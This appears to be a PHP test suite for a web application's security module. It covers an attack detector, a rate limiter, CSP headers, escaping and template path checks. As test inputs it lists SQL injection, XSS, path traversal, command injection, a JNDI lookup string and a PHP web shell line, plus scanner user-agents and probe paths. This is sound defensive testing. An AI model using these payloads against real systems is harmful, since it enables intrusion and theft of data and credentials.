<?php
use App\Security\Detector;
use App\Security\RateLimiter;
use App\Security\Headers;

$types = fn(string $field, string $v) => array_column(Detector::scanValue($field, $v), 'type');

test('SQL injection payloads are detected', function () use ($types) {
    foreach (["1' OR '1'='1", "admin' --", "1 UNION SELECT username,password FROM users", "1 union/**/all/**/select 1,2", "'; DROP TABLE students; --",
              "1 AND SLEEP(5)", "x' AND extractvalue(1,concat(0x7e,version()))--", "%27%20OR%20%271%27%3D%271", "1;waitfor delay '0:0:5'", "1' and benchmark(5000000,md5(1))#"] as $p)
        T::ok(in_array('sqli', $types('q', $p), true), "sqli not caught: $p");
});

test('XSS payloads are detected', function () use ($types) {
    foreach (['<script>alert(1)</script>', '"><img src=x onerror=alert(1)>', 'javascript:alert(document.cookie)', '<svg/onload=alert(1)>', '%3Cscript%3Ealert(1)%3C%2Fscript%3E',
              '&lt;script&gt;alert(1)&lt;/script&gt;', '<iframe src=//evil>', '<body onload=x()>'] as $p)
        T::ok(in_array('xss', $types('name', $p), true), "xss not caught: $p");
});

test('Path traversal, command and PHP injection are detected', function () use ($types) {
    T::ok(in_array('traversal', $types('file', '../../config/config.php'), true));
    T::ok(in_array('traversal', $types('file', '..%2f..%2fetc/passwd'), true));
    T::ok(in_array('traversal', $types('f', 'php://filter/convert.base64-encode/resource=index'), true));
    T::ok(in_array('cmd', $types('host', '127.0.0.1; cat /etc/passwd'), true));
    T::ok(in_array('cmd', $types('x', '${jndi:ldap://evil/a}'), true));
    T::ok(in_array('php', $types('x', '<?php system($_GET[c]); ?>'), true));
    T::ok(in_array('php', $types('x', 'eval(base64_decode("aGk="))'), true) || in_array('xss', $types('x', 'eval(base64_decode("aGk="))'), true));
});

test('Normal data is NOT flagged (no false alarms)', function () use ($types) {
    foreach (['Muhammad Ali', "D'Souza", "O'Brien", 'House # 12, Street-3, Gambat, Khairpur', 'ali.raza@gmail.com', '0300-1234567', '+92 300 1234567',
              'محمد علي', 'آفيس جو بجلي بل', 'Select the best course for you', 'Matric / Intermediate', 'DIT 2026-A Morning', 'Fee 5,000 - paid in cash',
              '42101-1234567-1', '2026-11-30', 'Please call me after 5 pm; thanks', 'C++ & Java programming', 'Union Council office road', 'Drop me a message', 'a-b-c -- note'] as $v)
        T::eq([], $types('name', $v), "false positive on: $v");
    T::eq([], $types('about', "We teach union, select and update skills.\nSince 2010 -- best institute"), 'free text');
    T::eq([], $types('password', "' OR 1=1 -- <script>"), 'password fields are never scanned');
});

test('Scanners, empty user-agent and probe paths are detected', function () {
    $t = fn($uri, $ua) => array_column(Detector::scanRequest($uri, $ua, []), 'type');
    T::ok(in_array('scanner', $t('/', 'sqlmap/1.7.2#stable (https://sqlmap.org)'), true));
    T::ok(in_array('scanner', $t('/', 'Mozilla/5.0 Nikto/2.5'), true));
    T::ok(in_array('no_agent', $t('/', ''), true));
    foreach (['/.env', '/wp-login.php', '/.git/config', '/phpmyadmin/', '/backup.sql', '/config/config.php', '/shell.php'] as $u) T::ok(in_array('probe', $t($u, 'Mozilla/5.0'), true), "probe: $u");
    T::eq([], $t('/app/students.php?course=3&gender=Female', 'Mozilla/5.0 (Windows NT 10.0) Chrome/130'), 'normal request');
    T::eq([], $t('/course/12-dit-course', 'Mozilla/5.0 (iPhone) Safari'), 'pretty url');
});

test('Nested POST arrays and attacks in keys are scanned', function () {
    $f = Detector::scanRequest('/x', 'Mozilla', ['post' => ['edu' => ['matric' => ['board' => '<script>x</script>']], '<svg onload=1>' => 'v']]);
    $fields = array_column($f, 'field');
    T::ok(in_array('post.edu[matric][board]', $fields, true), 'nested field');
    T::ok(in_array('post(key)', $fields, true), 'attack in key');
});

test('Rate limiter allows the limit, blocks after it, resets after the window', function () {
    RateLimiter::$memory = [];
    for ($i = 1; $i <= 5; $i++) T::ok(RateLimiter::hit('k', 5, 60, 1000), "hit $i");
    T::ok(!RateLimiter::hit('k', 5, 60, 1001), '6th hit blocked');
    T::ok(RateLimiter::hit('k', 5, 60, 1061), 'new window');
    T::ok(RateLimiter::hit('other', 5, 60, 1001), 'keys are separate');
    RateLimiter::clear('k'); T::ok(RateLimiter::hit('k', 1, 60, 1001), 'cleared');
    RateLimiter::$memory = null;
});

test('Content-Security-Policy blocks plugins / framing and allows needed CDNs', function () {
    $c = Headers::csp();
    foreach (["object-src 'none'", "frame-ancestors 'self'", "base-uri 'self'", 'https://cdnjs.cloudflare.com', 'https://www.facebook.com', "form-action 'self'"] as $x) T::ok(str_contains($c, $x), $x);
});

test('Output escaping and redirect safety helpers', function () {
    T::eq('&lt;script&gt;alert(&#039;x&#039;)&lt;/script&gt;', e("<script>alert('x')</script>"));
    T::eq('0.0.0.0', (function () { $o = $_SERVER['REMOTE_ADDR']; $_SERVER['REMOTE_ADDR'] = "1.2.3.4\r\nX: y"; $r = ip(); $_SERVER['REMOTE_ADDR'] = $o; return $r; })(), 'invalid REMOTE_ADDR');
});

test('Templates cannot be loaded outside /views', function () {
    T::throws(fn() => App\Core\View::path('../config/config'), 'traversal');
    T::throws(fn() => App\Core\View::path('site/../../inc/bootstrap'), 'traversal 2');
    T::throws(fn() => App\Core\View::path('nope/missing'), 'missing view');
    T::ok(is_file(App\Core\View::path('site/home')));
});
